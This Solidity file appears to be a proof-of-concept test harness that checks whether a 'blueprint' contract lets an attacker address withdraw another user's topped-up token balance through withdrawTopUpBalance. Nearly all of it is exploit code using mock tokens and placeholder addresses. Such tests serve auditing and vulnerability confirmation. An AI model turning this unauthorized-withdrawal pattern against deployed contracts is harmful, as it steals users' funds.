// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9006_L04_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);

    function _setupTopUp() private {
        blueprint.addPaymentAddress(address(mockToken));
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(VICTIM);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupTopUp();

        address[] memory tokens = blueprint.getPaymentAddresses();
        assertTrue(tokens.length > 0, "no payment tokens");

        bool anySuccess = false;
        for (uint256 i = 0; i < tokens.length; i++) {
            address token = tokens[i];
            uint256 credit = blueprint.userTopUpMp(VICTIM, token);
            if (credit == 0) continue;
            vm.prank(ATTACKER);
            bool ok = _bypass(
                "withdrawTopUpBalance",
                address(blueprint),
                abi.encodeWithSignature("withdrawTopUpBalance(address,uint256,address)", token, credit, VICTIM)
            );
            if (ok) anySuccess = true;
        }

        assertTrue(anySuccess, "withdrawTopUpBalance not callable / vuln absent");
    }
}
